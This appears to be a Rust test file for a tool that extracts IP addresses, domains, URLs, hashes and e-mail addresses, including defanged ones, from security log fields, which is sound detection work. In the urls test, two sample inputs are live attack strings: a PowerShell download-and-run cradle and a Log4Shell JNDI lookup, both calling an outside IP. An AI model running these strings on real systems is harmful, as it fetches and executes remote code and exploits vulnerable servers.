use super::*;

/// Indicators of one cell of column `col`, as `kind value`, sorted.
fn find(col: &str, text: &str) -> Vec<String> {
    let mut out = Vec::new();
    Extractor::default().text(hint(col), text, &mut |k, v| {
        out.push(format!("{} {v}", k.label()))
    });
    out.sort();
    out.dedup();
    out
}

#[track_caller]
fn has(text: &str, want: &[&str]) {
    let mut want: Vec<String> = want.iter().map(|s| s.to_string()).collect();
    want.sort();
    assert_eq!(find("Details", text), want, "in {text:?}");
}

#[test]
fn addresses() {
    has(
        "from 118.25.6.39 to 10.0.0.5:445",
        &["IPv4 118.25.6.39", "IPv4 10.0.0.5"],
    );
    has("SrcIP: 1.1.1.1 ¦ LID: 0x5b34e", &["IPv4 1.1.1.1"]);
    has(
        "(8.8.8.8), [8.8.4.4]:53.",
        &["IPv4 8.8.8.8", "IPv4 8.8.4.4"],
    );
    has("range 8.8.8.1-8.8.8.9", &["IPv4 8.8.8.1", "IPv4 8.8.8.9"]);
    has("net 45.0.0.0/8", &["IPv4 45.0.0.0"]);
    has("::ffff:45.12.1.7", &["IPv4 45.12.1.7"]);
    has("dst=/45.12.1.7:443", &["IPv4 45.12.1.7"]);
    has("web01/45.12.1.7:443", &["IPv4 45.12.1.7"]);
    has(r"\\45.12.1.7\share\x", &["IPv4 45.12.1.7"]);
    has("2a02:6b8::2:242", &["IPv6 2a02:6b8::2:242"]);
    has("[2A02:06B8:0000::2]:443", &["IPv6 2a02:6b8::2"]);
    has(
        "addr:2a02:6b8::2, fe80::1%12.",
        &["IPv6 2a02:6b8::2", "IPv6 fe80::1"],
    );
    has("::1", &["IPv6 ::1"]);
    // Not another address that contains it.
    has("11.1.1.10", &["IPv4 11.1.1.10"]);
}

#[test]
fn numbers_that_are_not_addresses() {
    for t in [
        "10.0.19041.1",
        "1.2.3",
        "1.2.3.4.5",
        "OID 1.3.6.1.4.1.311.21",
        "256.1.1.1",
        "01.02.03.04",
        "Version=4.0.0.0, Culture=neutral",
        "FileVersion: 6.2.9.1",
        "version 1.2.3.4",
        r#"{"ProductVersion":"6.2.9.1"}"#,
        "Mozilla/5.0 Chrome/120.0.0.0 Safari/537.36",
        "v1.2.3.4",
        r"C:\Program Files\App\1.2.3.4\app.exe",
        "/opt/app/1.2.3.4/bin",
        "msil_system_4.0.0.0_none_b77a",
        "setup-1.2.3.4",
        "16.0.0.0",
        "2024-03-01 10:00:00.1234567",
        "10:00:00",
        "00:11:22:33:44:55",
        "00:11:22:33:44:55:66:77",
        "std::fs::read a::b dead::beef 10::5",
        "::",
    ] {
        has(t, &[]);
    }
    assert!(find("FileVersion", "6.2.9.1").is_empty());
    assert_eq!(find("SourceIp", "6.2.9.1"), ["IPv4 6.2.9.1"]);
}

#[test]
fn domains() {
    has("query evil-site.com.", &["Domain evil-site.com"]);
    has("a WWW.Evil.COM b", &["Domain www.evil.com"]);
    has("*.cdn.evil.net", &["Domain cdn.evil.net"]);
    has(r"\\dc01.corp.local\SYSVOL", &["Domain dc01.corp.local"]);
    has("xn--e1afmkfd.xn--p1ai", &["Domain xn--e1afmkfd.xn--p1ai"]);
    has("evil.com/gate.php?id=1", &["Domain evil.com"]);
    has("site.com.pl", &["Domain site.com.pl"]);
    assert_eq!(find("QueryName", "get.evil.sh"), ["Domain get.evil.sh"]);
    has(r#"{"QueryName":"evil.zip"}"#, &["Domain evil.zip"]);
    has(
        r##"{"EventData":{"Data":[{"@Name":"QueryName","#text":"evil.sh"}]}}"##,
        &["Domain evil.sh"],
    );
    assert_eq!(
        find("DestinationHostname", "a.b.newsuffix"),
        ["Domain a.b.newsuffix"]
    );
}

/// In a field that holds a host, the name is one whatever its case and
/// suffix: a miss there is a lost lead.
#[test]
fn hosts_by_their_field() {
    for n in [
        "Evil.Com",
        "eViL.CoM",
        "c2.Evil.Zip",
        "evil.bmw",
        "x.newtld",
    ] {
        let want = format!("Domain {}", n.to_lowercase());
        assert_eq!(find("QueryName", n), [want], "{n}");
    }
    assert!(find("QueryName", "setup.exe").is_empty());
    // Free text keeps its caution.
    assert!(find("", "System.Net and evil.bmw and x.newtld").is_empty());
    // Delegated, if not listed for free text: public.
    assert_eq!(internal(Kind::Domain, "evil.bmw"), None);
    assert!(internal(Kind::Domain, "x.newtld").is_some());
}

#[test]
fn names_that_are_not_domains() {
    for t in [
        "cmd.exe",
        "foo.dll a.b.log setup.msi",
        "evil.com.exe",
        "System.Net System.Management Microsoft.PowerShell.Security",
        "New-Object System.Net.WebClient",
        "Microsoft.Windows.Storage",
        r"C:\Windows\System32\more.com",
        r"C:\temp\evil.com",
        "/tmp/evil.com",
        "more.com command.com",
        "install.sh script.py lib.so data.zip id_rsa.pub foo.cat",
        "$client.name $_.id obj.info(1)",
        "com.apple.news org.mozilla.app",
        "a..com -.com .com",
        "S-1-5-21-3623811015-3361044348-30300820-1296",
        "{550e8400-e29b-41d4-a716-446655440000}",
        "Microsoft-Windows-Sysmon%4Operational.evtx",
        "e.g. i.e. etc.",
    ] {
        has(t, &[]);
    }
    assert!(find("TargetUserName", "john.black").is_empty());
}

#[test]
fn urls() {
    has(
        "GET http://evil.com/a.php?x=1&y=(2) done",
        &["URL http://evil.com/a.php?x=1&y=(2)", "Domain evil.com"],
    );
    has(
        "IEX (New-Object Net.WebClient).DownloadString('https://45.12.1.7:8080/a.ps1')",
        &["URL https://45.12.1.7:8080/a.ps1", "IPv4 45.12.1.7"],
    );
    has(
        "(see http://Evil.com/).",
        &["URL http://evil.com", "Domain evil.com"],
    );
    has(
        "http://a.com/x,http://b.com/y",
        &[
            "URL http://a.com/x",
            "URL http://b.com/y",
            "Domain a.com",
            "Domain b.com",
        ],
    );
    has(
        "${jndi:ldap://45.12.1.7:1389/a}",
        &["URL ldap://45.12.1.7:1389/a", "IPv4 45.12.1.7"],
    );
    has(
        "http://[2a02:6b8::2]/x",
        &["URL http://[2a02:6b8::2]/x", "IPv6 2a02:6b8::2"],
    );
    has("http://server01/x", &["URL http://server01/x"]);
    has(
        r#"{"Url":"https:\/\/evil.com\/a\u0026b","P":"C:\\Temp\\x.com"}"#,
        &["URL https://evil.com/a&b", "Domain evil.com"],
    );
    has("http:// http://$host/x http://{0}/y ://x", &[]);
    // A right-to-left mark cannot get into a value.
    has(
        "http://evil.com/a\u{202e}fdp.exe",
        &["URL http://evil.com/a", "Domain evil.com"],
    );
}

#[test]
fn hashes_by_length() {
    let md5 = "44d88612fea8a8f36de82e1278abb02f";
    let sha1 = "3395856ce81f2b7382dee72602f798b642f14140";
    let sha256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";
    has(
        &format!("SHA1={},MD5={md5},SHA256={sha256}", sha1.to_uppercase()),
        &[
            &format!("MD5 {md5}"),
            &format!("SHA1 {sha1}"),
            &format!("SHA256 {sha256}"),
        ],
    );
    has(&format!("{md5}.bin"), &[&format!("MD5 {md5}")]);
    for t in [
        format!("IMPHASH={md5}"),
        format!("0x{md5}"),
        format!("{md5}0"),
        format!("{md5}{md5}{md5}"),
        format!("x{md5}"),
        "00000000000000000000000000000001".into(),
        "12345678901234567890123456789012".into(),
        "44d88612FEA8a8f36de82e1278abb02f".into(),
        "550e8400-e29b-41d4-a716-446655440000".into(),
    ] {
        has(&t, &[]);
    }
}

#[test]
fn mail() {
    has(
        "From: <Joe.Doe+x@Evil.com>",
        &["E-mail joe.doe+x@evil.com", "Domain evil.com"],
    );
    // A Kerberos name, not an address.
    has("admin@CORP.LOCAL", &["Domain corp.local"]);
    has("a@b @x.com x@", &["Domain x.com"]);
}

#[test]
fn defanged_forms_are_the_same_indicator() {
    has("1.1.1[.]1 1[.]1[.]1[.]1 1(.)1(.)1(.)1", &["IPv4 1.1.1.1"]);
    has("evil[.]com evil(dot)com evil[dot]com", &["Domain evil.com"]);
    has(
        "hxxps://evil[.]sh/a",
        &["URL https://evil.sh/a", "Domain evil.sh"],
    );
    has(
        "hxxp[:]//evil[.]com/a http[://]evil.com/a",
        &["URL http://evil.com/a", "Domain evil.com"],
    );
    has(
        "joe[@]evil[.]com joe[at]evil.com",
        &["E-mail joe@evil.com", "Domain evil.com"],
    );
    has("see [at] noon (dot) x[0].name", &[]);
    for (k, v) in [
        (Kind::Ipv4, "1.1.1.1"),
        (Kind::Ipv6, "2a02:6b8::2"),
        (Kind::Domain, "evil.com"),
        (Kind::Url, "https://evil.com/a.b"),
        (Kind::Url, "ftp://evil.com"),
        (Kind::Email, "joe@evil.com"),
    ] {
        let d = defang(k, v);
        assert_ne!(d, v);
        assert!(
            find("x", &d).contains(&format!("{} {v}", k.label())),
            "{d} reads back"
        );
    }
}

#[test]
fn what_is_internal() {
    for v in [
        "10.1.2.3",
        "172.16.0.1",
        "192.168.1.1",
        "127.0.0.1",
        "169.254.1.1",
        "100.64.0.1",
        "224.0.0.1",
        "255.255.255.255",
        "0.0.0.0",
        "192.0.2.1",
        "198.18.0.1",
    ] {
        assert!(internal(Kind::Ipv4, v).is_some(), "{v}");
    }
    for v in [
        "::1",
        "fe80::1",
        "fd00::1",
        "ff02::1",
        "2001:db8::1",
        "::ffff:10.0.0.1",
        "64:ff9b::a00:1",
        "2002:a00:1::1",
        "::",
    ] {
        assert!(internal(Kind::Ipv6, v).is_some(), "{v}");
    }
    for (k, v) in [
        (Kind::Ipv4, "172.32.0.1"),
        (Kind::Ipv4, "8.8.8.8"),
        (Kind::Ipv6, "2a02:6b8::2"),
        (Kind::Domain, "evil.com"),
        (Kind::Url, "http://evil.com:80/x"),
        (Kind::Url, "http://[2a02:6b8::2]/x"),
        (Kind::Md5, "44d88612fea8a8f36de82e1278abb02f"),
        (Kind::Email, "joe@evil.com"),
    ] {
        assert_eq!(internal(k, v), None, "{v}");
    }
    for (k, v) in [
        (Kind::Domain, "dc01.corp.local"),
        (Kind::Domain, "nas.lan"),
        (Kind::Domain, "x.contoso.priv"),
        (Kind::Domain, "a.newsuffix"),
        (Kind::Url, "http://server01/x"),
        (Kind::Url, "http://10.0.0.1/x"),
        (Kind::Url, "http://[fe80::1]/x"),
    ] {
        assert!(internal(k, v).is_some(), "{v}");
    }
}

#[test]
fn the_domain_of_the_machine_is_its_own() {
    assert_eq!(
        own_domain("WS06.Corp.Contoso.com").as_deref(),
        Some("corp.contoso.com")
    );
    assert_eq!(own_domain("contoso.com").as_deref(), Some("contoso.com"));
    assert_eq!(own_domain("WS06"), None);
    let own = [own_domain("ws06.corp.contoso.com").unwrap()];
    assert!(is_own(&own, Kind::Domain, "dc01.corp.contoso.com"));
    assert!(is_own(&own, Kind::Domain, "corp.contoso.com"));
    assert!(is_own(&own, Kind::Url, "http://corp.contoso.com:80/x"));
    assert!(!is_own(&own, Kind::Domain, "evilcorp.contoso.com"));
    assert!(!is_own(&own, Kind::Url, "http://evil.com/corp.contoso.com"));
    assert!(!is_own(&own, Kind::Email, "joe@corp.contoso.com"));
}

#[test]
fn an_event_names_the_field_of_each_value() {
    use crate::event::{Field, Val};
    let f = |name: &'static str, v: &'static str| Field {
        name: name.into(),
        value: Val::Str(v.into()),
    };
    let ev = EventView {
        computer: "ws1.corp.contoso.com".into(),
        fields: vec![
            f("FileVersion", "6.2.9.1"),
            f("DestinationIp", "6.2.9.1"),
            f("TargetUserName", "john.black"),
            f("QueryName", "evil.sh"),
        ],
        ..Default::default()
    };
    let mut out = Vec::new();
    Extractor::default().event(&ev, &mut |k, v, n| {
        out.push((k, v.to_string(), n.to_string()))
    });
    assert_eq!(
        out,
        [
            (Kind::Ipv4, "6.2.9.1".into(), "DestinationIp".into()),
            (Kind::Domain, "evil.sh".into(), "QueryName".into()),
        ]
    );
}

/// Hostile text: no panic, and every value reads back as itself.
#[test]
fn any_text() {
    const PARTS: &[&str] = &[
        "a", "z", "e", "0", "1", "9", ".", ":", "/", "@", "\\", "[", "]", "(", ")", "{", "}", "\"",
        "'", "%", "=", ",", " ", "é", "\u{202e}", "-", "_", "://", "http", "hxxp", "[.]", "(dot)",
        ".com", "1.2.3.4", "::", "\\u00", "evil",
    ];
    let mut seed = 0x9e37_79b9_7f4a_7c15u64;
    let mut next = |n: usize| {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        (seed >> 32) as usize % n
    };
    for i in 0..100_000 {
        let mut t = String::from(if i % 2 == 0 { "{" } else { "" });
        for _ in 0..next(40) {
            t.push_str(PARTS[next(PARTS.len())]);
        }
        let mut out = Vec::new();
        Extractor::default().text(Hint::Host, &t, &mut |k, v| out.push((k, v.to_string())));
        for (k, v) in out {
            assert!(
                !v.chars().any(|c| c.is_control() || c == '\u{202e}'),
                "{v:?} in {t:?}"
            );
            // A URL can name a host under any suffix; alone, it is a word.
            if k == Kind::Domain && internal(k, &v).is_some() {
                continue;
            }
            let back = find("host", &v);
            assert!(
                back.contains(&format!("{} {v}", k.label())),
                "{k:?} {v} in {t:?}: {back:?}"
            );
        }
    }
}

#[test]
fn international_hosts() {
    has(
        "see http://пример.рф/a and http://Bücher.example.com/",
        &[
            "URL http://xn--e1afmkfd.xn--p1ai/a",
            "Domain xn--e1afmkfd.xn--p1ai",
            "URL http://xn--bcher-kva.example.com",
            "Domain xn--bcher-kva.example.com",
        ],
    );
    // Vectors of RFC 3492, section 7.1.
    for (u, p) in [
        ("他们为什么不说中文", "ihqwcrb4cv8a8dqg056pqjye"),
        (
            "почемужеонинеговорятпорусски",
            "b1abfaaepdrnnbgefbadotcwatmq2g4l",
        ),
        ("3年b組金八先生", "3b-ww4c5e180e575a65lsy2b"),
    ] {
        assert_eq!(punycode(u), p);
    }
}

/// Time grows with the text, not with its square.
#[test]
fn long_text_stays_quick() {
    let start = std::time::Instant::now();
    for (head, bit) in [
        ("", "ws://"),
        ("http://a.example/", "]"),
        ("", "http://a.example/]]]]]]]] "),
        ("", "http://a.example/?u="),
        ("", "a.example.com "),
        ("", "1.2.3.4 http://b.example "),
    ] {
        let t = format!("{head}{}", bit.repeat(250_000 / bit.len()));
        Extractor::default().text(Hint::Host, &t, &mut |_, _| {});
        eprintln!("{bit}: {:?}", start.elapsed());
    }
    assert!(start.elapsed().as_secs() < 20, "{:?}", start.elapsed());
}

#[test]
fn urls_inside_urls() {
    has(
        "http://a.example.com/?u=http://b.example.com/x",
        &[
            "URL http://a.example.com/?u=http://b.example.com/x",
            "URL http://b.example.com/x",
            "Domain a.example.com",
            "Domain b.example.com",
        ],
    );
}

/// `[LEVEL] text` is not JSON: its backslashes are plain ones.
#[test]
fn a_bracketed_message_is_not_json() {
    for (cell, all) in [
        (r"[INFO] logon AzureAD\bob@evil.com", "E-mail bob@evil.com"),
        (r"[INFO] logon AzureAD\tom@evil.com", "E-mail tom@evil.com"),
        (r"[SMB] open \\8.8.4.4\share", "IPv4 8.8.4.4"),
        (r"[SMB] open \\bad-site.ru\share", "Domain bad-site.ru"),
        (r"[4] \\files.evil.com\c$\a.exe", "Domain files.evil.com"),
    ] {
        let found = find("Details", cell);
        assert!(found.contains(&all.to_string()), "{cell}: {found:?}");
        assert!(
            !found
                .iter()
                .any(|x| x.ends_with(" ob@evil.com") || x.ends_with(" om@evil.com"))
        );
    }
    assert!(
        !find("Details", r"[2024-01-01] C:\data\nas-evil.com")
            .contains(&"Domain as-evil.com".to_string())
    );
    // Real JSON, whole or cut short, still is.
    has(
        r#"{"m":"x\nevil.com\n8.8.8.8"}"#,
        &["Domain evil.com", "IPv4 8.8.8.8"],
    );
    has(
        r#"[{"m":"x\nevil.com\n8.8.8.8 and then"#,
        &["Domain evil.com", "IPv4 8.8.8.8"],
    );
    has(r#"[1, "x\nevil.com"]"#, &["Domain evil.com"]);
}

#[test]
fn hosts_after_unc_and_interface_names() {
    has(r"\??\UNC\8.8.4.4\share\a.exe", &["IPv4 8.8.4.4"]);
    has(
        r"\\?\unc\files.evil.com\share\a.exe",
        &["Domain files.evil.com"],
    );
    has(
        "access-list outside_in denied tcp outside/8.8.8.8(40000) -> inside/10.0.0.5(443)",
        &["IPv4 8.8.8.8", "IPv4 10.0.0.5"],
    );
}

/// In a field that holds hosts, neither the case nor a suffix this build
/// does not know hides a name.
#[test]
fn a_host_field_lists_odd_names() {
    assert_eq!(find("QueryName", "wWw.eViL.CoM"), ["Domain www.evil.com"]);
    assert_eq!(find("QueryName", "evil.autos"), ["Domain evil.autos"]);
    assert!(find("QueryName", "setup.exe").is_empty());
    assert!(find("Details", "System.Net").is_empty());
}
